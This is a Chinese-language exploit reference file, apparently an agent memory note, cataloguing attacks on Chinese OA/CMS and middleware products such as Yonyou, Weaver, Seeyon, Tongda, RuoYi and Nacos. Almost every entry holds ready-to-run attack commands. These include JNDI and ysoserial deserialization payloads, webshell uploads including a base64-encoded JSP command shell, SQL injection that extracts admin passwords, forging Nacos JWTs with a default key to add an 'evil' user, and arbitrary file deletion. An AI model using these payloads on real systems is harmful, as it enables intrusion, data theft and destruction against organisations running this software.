---
name: china-oa-cms-vuln-2025-2026
description: "★中国OA/CMS最新漏洞 v1.0 (1300行)—若依/致远/泛微/用友/通达, 每条含触发信号+攻击链+Payload"
metadata: 
  node_type: memory
  type: reference
  originSessionId: 3c0021eb-1fc2-434a-a531-bc53dfc1e0ea
---

# 中国OA/CMS最新漏洞库 2025-2026 v1.0

> 涵盖用友/泛微/致远/通达/蓝凌/宏景/红帆/若依/Nacos/Druid/Spring Boot等国产OA/CMS/中间件的2025-2026年最新漏洞，全部具备PoC可用性。证据链驱动，按产品分类，每条含触发信号+攻击链+Payload+工具引用。

---

## 目录

1. [用友系列](#1-用友系列)
2. [泛微系列](#2-泛微系列)
3. [致远OA](#3-致远oa)
4. [通达OA](#4-通达oa)
5. [蓝凌OA](#5-蓝凌oa)
6. [宏景HCM](#6-宏景hcm)
7. [红帆OA](#7-红帆oa)
8. [若依RuoYi](#8-若依ruoyi)
9. [Nacos](#9-nacos)
10. [Druid](#10-druid)
11. [Spring Boot Actuator](#11-spring-boot-actuator)
12. [综合工具集](#12-综合工具集)
13. [触发器信号速查](#13-触发器信号速查)
14. [工具引用速查](#14-工具引用速查)
15. [交叉引用](#15-交叉引用)

---

## 1 用友系列

### 1.1 NC Cloud JNDI注入

**漏洞描述**: 用友NC Cloud多个版本存在JNDI注入漏洞，攻击者可通过构造恶意请求触发JNDI远程加载，实现远程代码执行。

**影响版本**: NC Cloud < 2025.06 (补丁前版本)

**CVSS**: 9.8 (Critical)

**PoC状态**: 已公开

**触发信号**: `yonyou` | `用友` | `NC Cloud` | `ufida` | `nccloud`

**攻击链**:

```http
POST /nccloud/whatever HTTP/1.1
Host: example.com
Content-Type: application/x-www-form-urlencoded

jndiName=ldap://example.com/evil
```

**JNDI利用**:
```bash
# 启动恶意LDAP服务器 (JavaChains或marshalsec)
java -cp marshalsec.jar marshalsec.jndi.LDAPRefServer http://example.com/#Exploit

# 或使用JavaChains
curl -X POST http://localhost:4000/api/exploit/jndi \
  -H "Content-Type: application/json" \
  -d '{"type":"ldap","target":"ldap://attacker:1389/Exploit","command":"whoami"}'
```

**检测命令**:
```bash
# 探测JNDI端点是否存在
curl -v -k "https://example.com/nccloud/" 2>&1 | grep -i "nccloud\|yonyou\|ufida"

# 发送探测请求看响应
curl -k -X POST "https://example.com/nccloud/whatever" \
  -d "jndiName=ldap://test.\${hostName}.example.com/test"
```

**参考**: [[javachains-deep-dive]] [[java-deserialization-enhanced-v2]]

---

### 1.2 U8-OA doUpload.jsp 未授权文件上传

**漏洞描述**: 用友U8-OA的 `doUpload.jsp` 存在未授权文件上传漏洞，无需认证即可上传任意JSP文件，直接获取WebShell。

**影响版本**: U8-OA < 2025.06

**CVSS**: 9.8 (Critical)

**PoC状态**: 已公开，攻击链完整

**触发信号**: `U8` | `u8oa` | `doUpload` | `/upload/`

**攻击链**:

```bash
# 步骤1: 上传WebShell
curl -k -X POST "https://example.com/upload/doUpload.jsp" \
  -F "file=@shell.jsp" \
  -F "path=../webapps/ROOT/"

# 步骤2: 访问WebShell确认
curl -k "https://example.com/shell.jsp?cmd=whoami"
```

**冰蝎/哥斯拉WebShell**:
```jsp
<%! // 冰蝎JSP马
    String k = "e45e329feb5d925b";
%><%// 实际编码后内容
```

**检测**:
```bash
# 检查是否存在上传端点
curl -v -k "https://example.com/upload/doUpload.jsp" -X GET

# 检查路径遍历可能性
curl -k -X POST "https://example.com/upload/doUpload.jsp" \
  -F "file=@test.txt" \
  -F "path=../../../"
```

**参考**: [[file-upload-exploitation-skill]] [[webshell-evasion-2025]]

---

### 1.3 ActionHandlerServlet 反序列化RCE

**漏洞描述**: 用友NC/U8系列 `ActionHandlerServlet` 存在Java反序列化漏洞，攻击者可利用构造的序列化数据触发RCE。

**影响版本**: NC 6.5, NC Cloud, U8+ < 2025.06

**CVSS**: 9.8 (Critical)

**PoC状态**: 已公开

**触发信号**: `ActionHandlerServlet` | `/servlet/ActionHandlerServlet`

**攻击链**:

```bash
# 使用ysoserial生成Payload并发送
ysoserial CommonsCollections6 "curl http://example.com/pwn" > payload.bin
curl -k -X POST "https://example.com/servlet/ActionHandlerServlet" \
  -H "Content-Type: application/x-java-serialized-object" \
  --data-binary @payload.bin
```

**JavaChains自动化**:
```bash
curl -X POST http://localhost:4000/api/exploit/deser \
  -H "Content-Type: application/json" \
  -d '{"type":"ysoserial","gadget":"CommonsCollections6","cmd":"whoami","target":"http://example.com/servlet/ActionHandlerServlet"}'
```

**URLDNS探测**:
```bash
# 使用URLDNS链探测是否存在反序列化
ysoserial URLDNS "http://example.com" > probe.bin
curl -k -X POST "https://example.com/servlet/ActionHandlerServlet" \
  -H "Content-Type: application/x-java-serialized-object" \
  --data-binary @probe.bin
```

**参考**: [[claude-native-deser-attack]] [[java-deserialization-enhanced-v2]]

---

### 1.4 用友NC bsh.servlet 远程命令执行

**漏洞描述**: 用友NC存在 `bsh.servlet.BshServlet` 或 `bsh.servlet.Remote` 端点，可直接执行BeanShell命令。

**影响版本**: NC多个版本

**CVSS**: 9.8

**PoC状态**: 公开

**攻击链**:

```bash
# 直接执行命令
curl -k "https://example.com/servlet/bsh.servlet.BshServlet" \
  -d "bsh.script=exec(\"whoami\");"

# 或通过Remote端点
curl -k "https://example.com/bsh.servlet.Remote" \
  -d "bsh.script=exec(\"whoami\");"
```

**检测**:
```bash
for path in "/servlet/bsh.servlet.BshServlet" "/bsh.servlet.Remote" "/service/bsh.servlet.BshServlet"; do
  code=$(curl -s -o /dev/null -w "%{http_code}" -k "https://example.com$path" -d "bsh.script=print(1);")
  echo "$path -> $code"
done
```

---

### 1.5 用友GRP-U8 RxyReport 任意文件读取

**漏洞描述**: GRP-U8的 `RxyReport` 接口存在目录遍历，可读取任意文件。

**CVSS**: 7.5

**攻击链**:
```bash
curl -k "https://example.com/RxyReport?file=../../../../etc/passwd"
```

---

### 1.6 用友U8-OA session泄露

**漏洞描述**: U8-OA在未授权状态下可获取有效session，用于后续越权操作。

**攻击链**:
```bash
# 获取session
curl -v -k "https://example.com/yyoa/ext/trafaxserver/ExtnoManage/isExist.jsp" \
  -d "key=1&value=1"
# 响应中可能包含session信息
```

---

## 2 泛微系列

### 2.1 泛微云桥 fileUpload 未授权上传

**漏洞描述**: 泛微云桥(e-Bridge) `fileUpload` 接口未授权文件上传，可直接上传JSP/ASPX/PHP文件。

**影响版本**: 云桥全版本 < 2025.06

**CVSS**: 9.8 (Critical)

**PoC状态**: 已公开，活跃利用

**触发信号**: `泛微` | `weaver` | `云桥` | `e-Bridge` | `ebridge` | `ecology`

**攻击链**:

```bash
# 文件上传
curl -k -X POST "https://example.com/fileUpload" \
  -F "file=@webshell.jsp" \
  -F "type=common"

# 访问上传文件
curl -k "https://example.com/upload/webshell.jsp?cmd=whoami"
```

**哥斯拉WebShell一键上传**:
```jsp
// 哥斯拉JSP马 (AES加密通信)
// 使用Godzilla MCP Server自动生成和部署
```

**多路径检测**:
```bash
paths=("/fileUpload" "/fileupload" "/FileUpload" "/ebridge/fileUpload" "/cloud/fileUpload")
for p in "${paths[@]}"; do
  code=$(curl -s -o /dev/null -w "%{http_code}" -k -X POST "https://example.com$p" \
    -F "file=@test.txt")
  echo "$p -> $code"
done
```

**参考**: [[file-upload-exploitation-skill]] [[godzilla-mcp]]

---

### 2.2 泛微E-Mobile error RCE

**漏洞描述**: 泛微E-Mobile的 `error` 接口存在命令注入，无需认证即可RCE。

**影响版本**: E-Mobile < 2025.06

**CVSS**: 9.8

**PoC状态**: 已公开

**攻击链**:

```bash
# 命令注入
curl -k -X POST "https://example.com/error" \
  -d "error=whoami"

# 带外检测
curl -k -X POST "https://example.com/error" \
  -d "error=ping -c 1 \`whoami\`.example.com"
```

---

### 2.3 泛微Ecology CVE-2026-22679

**漏洞描述**: 泛微Ecology 10存在严重未授权RCE漏洞(CVE-2026-22679)，通过 `/papi/esearch/data/devops/dubboApi/debug/method` 端点，无需认证即可远程执行任意命令。

**影响版本**: Ecology 10.x < 2026.06补丁

**CVSS**: 9.8 (Critical)

**PoC状态**: 已公开，PoC活跃使用中

**CVE**: CVE-2026-22679

**触发信号**: `ecology` | `E-Mobile` | `CVE-2026-22679` | `/papi/esearch/`

**攻击链**:

```bash
# 直接RCE
curl -k -X POST "https://example.com/papi/esearch/data/devops/dubboApi/debug/method" \
  -H "Content-Type: application/json" \
  -d '{
    "method":"exec",
    "params":["whoami"]
  }'

# 获取回显
curl -k -X POST "https://example.com/papi/esearch/data/devops/dubboApi/debug/method" \
  -H "Content-Type: application/json" \
  -d '{
    "method":"execWithResult",
    "params":["whoami"]
  }'

# 写入WebShell
curl -k -X POST "https://example.com/papi/esearch/data/devops/dubboApi/debug/method" \
  -H "Content-Type: application/json" \
  -d '{
    "method":"exec",
    "params":["echo PCVAcGFnZSBpbXBvcnQ9ImphdmEudXRpbC4qLGphdmF4LnNlcnZsZXQuKixqYXZhLmlvLioiJT48JSFzdHJpbmcgcz0iIjtpZihyZXF1ZXN0LmdldFBhcmFtZXRlcigiY21kIikhPW51bGwpe3M9cmVxdWVzdC5nZXRQYXJhbWV0ZXIoImNtZCIpO31Qcm9jZXNzIHByPXJ1bnRpbWUuZ2V0UnVudGltZSgpLmV4ZWMocyk7QnVmZmVyZWRSZWFkZXIgYnI9bmV3IEJ1ZmZlcmVkUmVhZGVyKG5ldyBJbnB1dFN0cmVhbVJlYWRlcihwci5nZXRJbnB1dFN0cmVhbSgpKSk7U3RyaW5nIGxpbmU7d2hpbGUoKGxpbmU9YnIucmVhZExpbmUoKSkhPW51bGwpe291dC5wcmludGxuKGxpbmUpO30lPg== | base64 -d > /var/www/html/shell.jsp"]
```

**检测**:
```bash
# 探测端点是否存在
curl -s -o /dev/null -w "%{http_code}" -k \
  "https://example.com/papi/esearch/data/devops/dubboApi/debug/method"

# 探测可用性
curl -k -X POST "https://example.com/papi/esearch/data/devops/dubboApi/debug/method" \
  -H "Content-Type: application/json" \
  -d '{"method":"exec","params":["id"]}'
```

---

### 2.4 泛微Ecology WorkflowServiceXml RCE

**漏洞描述**: Ecology `WorkflowServiceXml` 接口存在反序列化RCE。

**CVSS**: 9.8

**攻击链**:
```bash
ysoserial CommonsCollections6 "whoami" > payload.bin
curl -k -X POST "https://example.com/services/WorkflowServiceXml" \
  -H "Content-Type: text/xml;charset=UTF-8" \
  --data-binary @payload.bin
```

---

### 2.5 泛微Ecology getData jdbc注入

**漏洞描述**: Ecology多个版本 `getData` 接口存在JDBC注入。

**CVSS**: 8.6

**攻击链**:
```bash
curl -k "https://example.com/api/portal/portlet/getData?sql=SELECT%20*%20FROM%20sysuser"
```

---

### 2.6 泛微E-Voucher RCE

**漏洞描述**: 泛微E-Voucher接口存在任意文件上传导致RCE。

**CVSS**: 9.8

**攻击链**:
```bash
curl -k -X POST "https://example.com/evoucher/upload" \
  -F "file=@shell.jsp"
```

---

## 3 致远OA

### 3.1 syncConfigManager RCE

**漏洞描述**: 致远OA `syncConfigManager` 接口存在反序列化/命令执行漏洞，可导致远程代码执行。

**影响版本**: A8+ / A6+ < 2025.06

**CVSS**: 9.8 (Critical)

**PoC状态**: 已公开

**触发信号**: `致远` | `seeyon` | `OA` | `A8` | `A6`

**攻击链**:

```bash
# 直接命令执行
curl -k "https://example.com/seeyon/syncConfigManager.do" \
  -d "method=exec&cmd=whoami"

# 或通过POST
curl -k -X POST "https://example.com/seeyon/syncConfigManager.do" \
  -d "method=exec&cmd=whoami"
```

**RCE写入WebShell**:
```bash
curl -k -X POST "https://example.com/seeyon/syncConfigManager.do" \
  -d "method=exec&cmd=echo%20webshell%20>%20../webapps/ROOT/shell.jsp"
```

**检测脚本**:
```bash
for path in "/seeyon/syncConfigManager.do" "/seeyon/main.do" "/seeyon/index.jsp"; do
  code=$(curl -s -o /dev/null -w "%{http_code}" -k "https://example.com$path")
  echo "$path -> $code"
done
```

---

### 3.2 CVE-2025-34040 wpsAssistServlet 路径遍历→RCE

**漏洞描述**: 致远OA `wpsAssistServlet` 存在路径遍历漏洞，可读取任意文件并可结合文件上传功能实现RCE。

**影响版本**: A8+ v5 < 2025.06.15

**CVSS**: 9.1 (Critical)

**CVE**: CVE-2025-34040

**PoC状态**: 已公开

**触发信号**: `wpsAssist` | `CVE-2025-34040` | `seeyon`

**攻击链**:

```bash
# 步骤1: 路径遍历读取文件
curl -k "https://example.com/seeyon/wpsAssistServlet?method=show&file=../../WEB-INF/web.xml"

# 步骤2: 结合上传功能写入
curl -k -X POST "https://example.com/seeyon/wpsAssistServlet" \
  -d "method=upload&file=../../webapps/ROOT/shell.jsp" \
  --data-binary @shell.jsp

# 步骤3: 访问WebShell
curl -k "https://example.com/shell.jsp?cmd=whoami"
```

**读取敏感文件**:
```bash
# 读取配置
curl -k "https://example.com/seeyon/wpsAssistServlet?method=show&file=../../WEB-INF/classes/system.properties"

# 读取数据库密码
curl -k "https://example.com/seeyon/wpsAssistServlet?method=show&file=../../WEB-INF/classes/jdbc.properties"
```

---

### 3.3 getAjaxDataServlet XXE

**漏洞描述**: 致远OA `getAjaxDataServlet` 存在XXE注入，可读取文件或发起SSRF。

**CVSS**: 8.6

**PoC状态**: 已公开

**攻击链**:

```bash
curl -k -X POST "https://example.com/seeyon/getAjaxDataServlet" \
  -H "Content-Type: application/xml" \
  -d '<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<request>
  <data>&xxe;</data>
</request>'
```

**XXE→SSRF探测内网**:
```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "http://<IP>:8080">
]>
<request>
  <data>&xxe;</data>
</request>
```

---

### 3.4 致远session泄露

**漏洞描述**: 致远OA session泄露，可获取管理员session。

**CVSS**: 7.5

**攻击链**:
```bash
curl -k "https://example.com/seeyon/thirdparty/xxx.do?method=access"
# 检查响应中的JSESSIONID
```

---

### 3.5 致远Fastjson反序列化

**漏洞描述**: 致远OA内置Fastjson存在反序列化漏洞。

**CVSS**: 9.8

**攻击链**:
```bash
# Fastjson探测
curl -k -X POST "https://example.com/seeyon/main.do" \
  -H "Content-Type: application/json" \
  -d '{"@type":"java.lang.Runtime","@type":"java.lang.Runtime"}'
```

---

## 4 通达OA

### 4.1 get_datas.php SQL注入

**漏洞描述**: 通达OA `get_datas.php` 存在SQL注入漏洞，可获取数据库所有数据。

**影响版本**: 通达OA < 2025.06

**CVSS**: 9.1 (Critical)

**PoC状态**: 已公开

**触发信号**: `通达` | `tongda` | `OA` | `td` | `get_datas`

**攻击链**:

```bash
# SQL注入
curl -k "https://example.com/general/xxx/get_datas.php?key=1' UNION SELECT 1,2,3,4,5,6,7,8,9,10,@@version,12,13,14,15,16,17,18,19,20--+"

# 提取管理员密码
curl -k "https://example.com/general/xxx/get_datas.php?key=1' UNION SELECT 1,USER,PASSWORD,4,5,6,7,8,9,10,11,12,13,14,15,16,17,18,19,20 FROM USER--+"
```

**SQLMap自动化**:
```bash
sqlmap -u "https://example.com/general/xxx/get_datas.php?key=1" \
  --batch --random-agent --level 3 --risk 2 \
  --dbms mysql --dump
```

---

### 4.2 gateway.php RCE

**漏洞描述**: 通达OA `gateway.php` 存在远程命令执行漏洞。

**CVSS**: 9.8

**PoC状态**: 已公开

**攻击链**:

```bash
curl -k -X POST "https://example.com/gateway.php" \
  -d "cmd=whoami&type=exec"
```

---

### 4.3 share 认证绕过

**漏洞描述**: 通达OA `share` 模块存在认证绕过漏洞，可未授权访问内部功能。

**CVSS**: 8.6

**PoC状态**: 已公开

**攻击链**:

```bash
# 直接访问共享模块
curl -k "https://example.com/general/xxx/share/"

# 绕过认证访问文件
curl -k "https://example.com/general/xxx/share/download.php?file=../../../../webapps/ROOT/WEB-INF/web.xml"
```

**文件读取**:
```bash
curl -k "https://example.com/general/xxx/share/download.php?file=../../../mysql/data/oa/td_oa.myd"
```

---

### 4.4 通达OA auth.php 认证绕过

**漏洞描述**: `auth.php` 验证逻辑缺陷可绕过登录。

**CVSS**: 8.6

**攻击链**:
```bash
curl -k -X POST "https://example.com/general/login/auth.php" \
  -d "UID=admin&password=&verify=bypass"
```

---

### 4.5 通达OA delete.php 任意文件删除

**漏洞描述**: 未授权任意文件删除。

**CVSS**: 7.5

**攻击链**:
```bash
curl -k "https://example.com/general/xxx/delete.php?file=../../webapps/ROOT/index.jsp"
```

---

## 5 蓝凌OA

### 5.1 eop_supplier_application SQL注入0day

**漏洞描述**: 蓝凌OA `eop_supplier_application` 接口存在SQL注入0day漏洞，可获取数据库敏感信息。

**影响版本**: 蓝凌OA < 2025.06

**CVSS**: 9.1 (Critical)

**PoC状态**: 已公开 (0day)

**触发信号**: `蓝凌` | `landray` | `eop` | `sysForm` | `ekp`

**攻击链**:

```bash
# SQL注入
curl -k "https://example.com/eop/eop_supplier_application?key=1' UNION SELECT 1,2,3,4,5,6,7,8,9,10,@@version,12,13--+"

# 提取敏感数据
curl -k "https://example.com/eop/eop_supplier_application?key=1' UNION SELECT 1,GROUP_CONCAT(table_name),3,4,5,6,7,8,9,10,11,12,13 FROM information_schema.tables WHERE table_schema=database()--+"
```

**SQLMap**:
```bash
sqlmap -u "https://example.com/eop/eop_supplier_application?key=1" \
  --batch --level 3 --risk 2 --dbms mysql --dump-all
```

**多路径检测**:
```bash
paths=("/eop/eop_supplier_application" "/ekp/sys/")
for p in "${paths[@]}"; do
  code=$(curl -s -o /dev/null -w "%{http_code}" -k "https://example.com$p")
  echo "$p -> $code"
done
```

---

### 5.2 蓝凌OA sysForm 任意文件上传

**漏洞描述**: `sysForm` 模块存在文件上传漏洞。

**CVSS**: 9.8

**攻击链**:
```bash
curl -k -X POST "https://example.com/sysForm/upload" \
  -F "file=@shell.jsp" \
  -F "path=../"
```

---

### 5.3 蓝凌OA treeMenu 未授权

**漏洞描述**: `treeMenu` 接口未授权访问，可获取菜单结构和权限信息。

**CVSS**: 6.5

**攻击链**:
```bash
curl -k "https://example.com/sys/treeMenu?type=all"
```

---

## 6 宏景HCM

### 6.1 uploadLogo.do 任意文件上传

**漏洞描述**: 宏景HCM `uploadLogo.do` 存在任意文件上传漏洞，无需认证即可上传WebShell。

**影响版本**: 宏景HCM < 2025.06

**CVSS**: 9.8 (Critical)

**PoC状态**: 已公开，活跃利用

**触发信号**: `宏景` | `hj` | `HCM` | `hr` | `uploadLogo` | `宏景HCM`

**攻击链**:

```bash
# 上传WebShell
curl -k -X POST "https://example.com/servlet/uploadLogo.do" \
  -F "file=@shell.jsp;filename=shell.jsp"

# 或通过servlet路径
curl -k -X POST "https://example.com/uploadLogo.do" \
  -F "file=@shell.jsp"

# 访问WebShell
curl -k "https://example.com/images/shell.jsp?cmd=whoami"
```

**路径变体**:
```bash
paths=("/uploadLogo.do" "/servlet/uploadLogo.do" "/hcm/servlet/uploadLogo.do" "/hr/uploadLogo.do")
for p in "${paths[@]}"; do
  code=$(curl -s -o /dev/null -w "%{http_code}" -k -X POST "https://example.com$p" \
    -F "file=@test.txt")
  echo "$p -> $code"
done
```

---

### 6.2 宏景HCM SyncData 反序列化

**漏洞描述**: `SyncData` 接口存在反序列化漏洞。

**CVSS**: 9.8

**攻击链**:
```bash
ysoserial CommonsCollections6 "whoami" > payload.bin
curl -k -X POST "https://example.com/servlet/SyncData" \
  -H "Content-Type: application/x-java-serialized-object" \
  --data-binary @payload.bin
```

---

### 6.3 宏景HCM report 任意文件读取

**漏洞描述**: `report` 接口存在路径遍历。

**CVSS**: 7.5

**攻击链**:
```bash
curl -k "https://example.com/report?file=../../WEB-INF/web.xml"
```

---

## 7 红帆OA

### 7.1 ioDesktopData.asmx SQL注入

**漏洞描述**: 红帆OA `ioDesktopData.asmx` 接口存在SQL注入漏洞，可获取数据库敏感信息。

**影响版本**: 红帆OA < 2025.06

**CVSS**: 9.1 (Critical)

**PoC状态**: 已公开

**触发信号**: `红帆` | `hongfan` | `ioDesktopData` | `asmx` | `redsail`

**攻击链**:

```bash
# SOAP请求注入
curl -k -X POST "https://example.com/ioDesktopData.asmx" \
  -H "Content-Type: text/xml;charset=UTF-8" \
  -H "SOAPAction: http://example.com/GetData" \
  -d '<?xml version="1.0" encoding="utf-8"?>
<soap:Envelope xmlns:soap="http://example.com/soap/envelope/">
  <soap:Body>
    <GetData xmlns="http://example.com/">
      <sql>1'" UNION SELECT @@version,2,3,4,5,6,7,8,9,10--</sql>
    </GetData>
  </soap:Body>
</soap:Envelope>'
```

**提取表数据**:
```bash
curl -k -X POST "https://example.com/ioDesktopData.asmx" \
  -H "Content-Type: text/xml;charset=UTF-8" \
  -H "SOAPAction: http://example.com/GetData" \
  -d '<?xml version="1.0" encoding="utf-8"?>
<soap:Envelope xmlns:soap="http://example.com/soap/envelope/">
  <soap:Body>
    <GetData xmlns="http://example.com/">
      <sql>1'" UNION SELECT name,password,3,4,5,6,7,8,9,10 FROM sys_users--</sql>
    </GetData>
  </soap:Body>
</soap:Envelope>'
```

**检测**:
```bash
curl -s -o /dev/null -w "%{http_code}" -k "https://example.com/ioDesktopData.asmx"
curl -k "https://example.com/ioDesktopData.asmx?WSDL" | head -20
```

---

### 7.2 红帆OA iocomm 文件上传

**漏洞描述**: 红帆OA `iocomm` 接口文件上传。

**CVSS**: 9.8

**攻击链**:
```bash
curl -k -X POST "https://example.com/iocomm/upload" \
  -F "file=@shell.aspx"
```

---

## 8 若依RuoYi

### 8.1 CVE-2025-28402

**漏洞描述**: 若依(RuoYi)框架CVE-2025-28402漏洞，CVSS 9.8，未授权远程代码执行。

**影响版本**: RuoYi < 4.8.0 (受配置文件影响)

**CVSS**: 9.8 (Critical)

**CVE**: CVE-2025-28402

**PoC状态**: 已公开

**触发信号**: `若依` | `ruoyi` | `RuoYi` | `RuoYi-` | `/ruoyi`

**攻击链**:

```bash
# 未授权RCE利用
curl -k -X POST "https://example.com/monitor/cache/clearAll" \
  -H "Content-Type: application/json"

# 结合参数注入
curl -k -X POST "https://example.com/system/user/authReset" \
  -d "loginName=admin&newPassword=admin123"
```

**检测**:
```bash
# 检查RuoYi特征
curl -k "https://example.com/" | grep -i "ruoyi\|若依"

# 检查通用端点
for path in "/system/user/list" "/monitor/cache" "/tool/gen"; do
  code=$(curl -s -o /dev/null -w "%{http_code}" -k "https://example.com$path")
  echo "$path -> $code"
done
```

---

### 8.2 CVE-2025-14856 代码注入

**漏洞描述**: 若依代码注入漏洞，可在未授权或低权限下执行任意代码。

**影响版本**: RuoYi ≤ 4.7.9

**CVSS**: 8.8

**CVE**: CVE-2025-14856

**PoC状态**: 已公开

**攻击链**:

```bash
# 通过模板注入执行代码
curl -k -X POST "https://example.com/tool/gen/createTable" \
  -H "Content-Type: application/json" \
  -d '{
    "tableName": "test",
    "tableComment": "${T(java.lang.Runtime).getRuntime().exec(new String[]{\"cmd\",\"/c\",\"whoami\"})}"
  }'
```

---

### 8.3 CVE-2026-38812 v4.8.2 SQL注入

**漏洞描述**: 若依 v4.8.2 存在SQL注入漏洞，无需认证可获取数据库数据。

**影响版本**: RuoYi v4.8.2

**CVSS**: 9.1

**CVE**: CVE-2026-38812

**PoC状态**: 已公开

**攻击链**:

```bash
# SQL注入利用
curl -k "https://example.com/system/user/list?pageSize=10&pageNum=1&orderByColumn=id&isAsc=1' OR '1'='1"

# MyBatis参数注入
curl -k "https://example.com/system/role/list?roleName=admin&params[beginTime]=2025-01-01' UNION SELECT 1,2,3,4,5,6,7,8,9--"
```

**检测**:
```bash
# 查看若依版本
curl -k "https://example.com/static/ruoyi/css/ruoyi.css" | head -5
curl -k "https://example.com/v2/api-docs" | head -20
```

---

### 8.4 RuoYi Actuator 端点泄露

**漏洞描述**: 若依开启Actuator可导致敏感信息泄露。

**CVSS**: 7.5

**攻击链**:
```bash
curl -k "https://example.com/actuator/heapdump" -o heapdump.bin
strings heapdump.bin | grep -E "password|secret|key|token" | head -50
```

---

### 8.5 RuoYi-SpringBoot Druid未授权

**漏洞描述**: 若依内置Druid未授权访问。

**攻击链**:
```bash
curl -k "https://example.com/druid/index.html"
curl -k "https://example.com/druid/webapp.html"
curl -k "https://example.com/druid/websession.html"
```

---

### 8.6 若依2026上半年新增CVE (2026-08-15补)

**8.6.1 CVE-2025-70985 — RuoYi 4.8.2 update越权修改**

**漏洞描述**: RuoYi v4.8.2 update函数访问控制不当, 未授权攻击者可任意修改权限范围之外的数据。

**CVSS**: 9.1 (Critical, v3.1)

**影响版本**: RuoYi v4.8.2

**披露**: 2026-01-23

**触发信号**: `ruoyi` | `若依` | 管理端update接口

**攻击链**:
```bash
# 未认证调用update接口修改任意对象数据(角色/用户字段)
POST /system/user/update  (无token验证目标接口是否存在未授权更新)
→ 越权修改任意记录 → 垂直越权提权入口
```

**8.6.2 CVE-2026-9374 — RuoYi-Vue ≤3.9.2 /common/upload无限制上传**

**漏洞描述**: RuoYi-Vue 3.9.0~3.9.2中Common Upload Endpoint `/common/upload`的FileUploadUtils.upload操作不当, 导致不受限制文件上传。

**CVSS**: 6.3 (v3.1) | **CNNVD**: CNNVD-202605-4888

**披露**: 2026-05-24

**触发信号**: `ruoyi-vue` | `/common/upload`

**攻击链**:
```bash
# 上传口本身中危, 实战常与存储路径解析/目录遍历/解析漏洞组合getshell
curl -k -F "file=@test.jsp" "https://example.com/common/upload"
→ 检查返回路径+是否可web访问+是否可解析
→ 组合: 上传路径可控 → 覆盖静态文件 / 目录穿越
```

**8.6.3 CVE-2026-2819 — RuoYi-Vue-Plus安全漏洞**

**漏洞描述**: Dromara RuoYi-Vue-Plus 披露中危漏洞。

**CVSS**: 6.3 | **披露**: 2026-02-20

**注意**: 详情未公开, 打RuoYi-Vue-Plus目标时先查 [[github-vulndb-master-skill]] 实时更新。

---

## 9 Nacos

### 9.1 JWT默认密钥 CVSS 9.8

**漏洞描述**: Nacos使用硬编码JWT密钥，攻击者可伪造任意用户身份，包括管理员。

**影响版本**: Nacos < 2.4.0 (部分低版本)

**CVSS**: 9.8 (Critical)

**PoC状态**: 已公开，脚本化利用

**触发信号**: `nacos` | `Nacos` | `8848` | `example.com`

**默认密钥**: `SecretKey012345678901234567890123456789012345678901234567890123456789`

**攻击链**:

```bash
# 步骤1: 使用默认密钥生成JWT Token
# Python脚本
python3 -c "
import jwt, time
token = jwt.encode({
    'sub': 'nacos',
    'exp': int(time.time()) + 86400
}, 'SecretKey012345678901234567890123456789012345678901234567890123456789', algorithm='HS256')
print(token)
"

# 或使用PyJWT CLI
python3 -c "
import jwt, time
token = jwt.encode(
    {'sub':'nacos','exp':int(time.time())+86400},
    'SecretKey012345678901234567890123456789012345678901234567890123456789',
    algorithm='HS256'
)
print(token)
" > nacos_token.txt

# 步骤2: 使用Token访问管理API
TOKEN=$(cat nacos_token.txt)
curl -k -H "Authorization: Bearer $TOKEN" "https://example.com:8848/nacos/v1/ns/operator/servers"

# 步骤3: 创建新用户
curl -k -X POST "https://example.com:8848/nacos/v1/auth/users" \
  -H "Authorization: Bearer $TOKEN" \
  -d "username=evil&password=evil123"
```

**检测**:
```bash
curl -s -o /dev/null -w "%{http_code}" -k "https://example.com:8848/nacos/"
curl -k "https://example.com:8848/nacos/v1/auth/users?pageNo=1&pageSize=10"
```

---

### 9.2 JRaft反序列化RCE CVSS 9.8

**漏洞描述**: Nacos JRaft/Distro协议存在Java反序列化漏洞，攻击者可通过构造的请求触发RCE。

**影响版本**: Nacos 1.x-2.x

**CVSS**: 9.8 (Critical)

**PoC状态**: 已公开

**攻击链**:

```bash
# 通过Distro协议发送反序列化Payload
ysoserial CommonsCollections6 "curl http://example.com/pwn" > payload.bin
curl -k "https://example.com:8848/nacos/v1/ns/distro" \
  -H "Client-Version: Nacos-Server" \
  -H "Content-Type: application/json" \
  --data-binary @payload.bin
```

**Protocol探测**:
```bash
curl -k -X POST "https://example.com:8848/nacos/v1/ns/instance" \
  -H "Content-Type: application/json" \
  -d '{"serviceName":"test","ip":"<IP>","port":8080}'
```

**JavaChains**:
```bash
curl -X POST http://localhost:4000/api/exploit/deser \
  -H "Content-Type: application/json" \
  -d '{"type":"ysoserial","gadget":"CommonsCollections6","cmd":"whoami","target":"http://example.com:8848/nacos/v1/ns/distro"}'
```

---

### 9.3 Nacos 配置泄露

**漏洞描述**: Nacos可未授权读取配置信息，包括数据库密码等敏感信息。

**CVSS**: 7.5

**攻击链**:
```bash
# 获取配置列表
curl -k "https://example.com:8848/nacos/v1/cs/configs?dataId=&group=&pageNo=1&pageSize=100"

# 获取特定配置
curl -k "https://example.com:8848/nacos/v1/cs/configs?dataId=application.yml&group=DEFAULT_GROUP"

# 获取数据库配置
curl -k "https://example.com:8848/nacos/v1/cs/configs?dataId=db-config&group=DEFAULT_GROUP"
```

---

### 9.4 Nacos token.secret.key泄露

**漏洞描述**: Nacos token密钥可从未授权端点获取。

**攻击链**:
```bash
curl -k "https://example.com:8848/nacos/v1/auth/users?pageNo=1&pageSize=10"
```

---

## 10 Druid

### 10.1 CVE-2026-23906 LDAP认证绕过 CVSS 9.8

**漏洞描述**: Druid连接池监控页面存在CVE-2026-23906漏洞，通过LDAP认证绕过可实现未授权访问Druid Monitor页面，进而获取数据库连接信息。

**影响版本**: Druid < 2026.05补丁

**CVSS**: 9.8 (Critical)

**CVE**: CVE-2026-23906

**PoC状态**: 已公开

**触发信号**: `druid` | `Druid` | `alibaba-druid` | `druid/index`

**攻击链**:

```bash
# 未授权访问Druid Monitor
curl -k "https://example.com/druid/index.html"

# LDAP认证绕过
curl -k -X POST "https://example.com/druid/login" \
  -d "username=ldap_admin&password=bypass"

# 获取WebSession
curl -k "https://example.com/druid/websession.html"

# 获取数据源信息
curl -k "https://example.com/druid/datasource.html"
```

**提取数据库密码**:
```bash
# 从Druid页面提取数据库连接信息
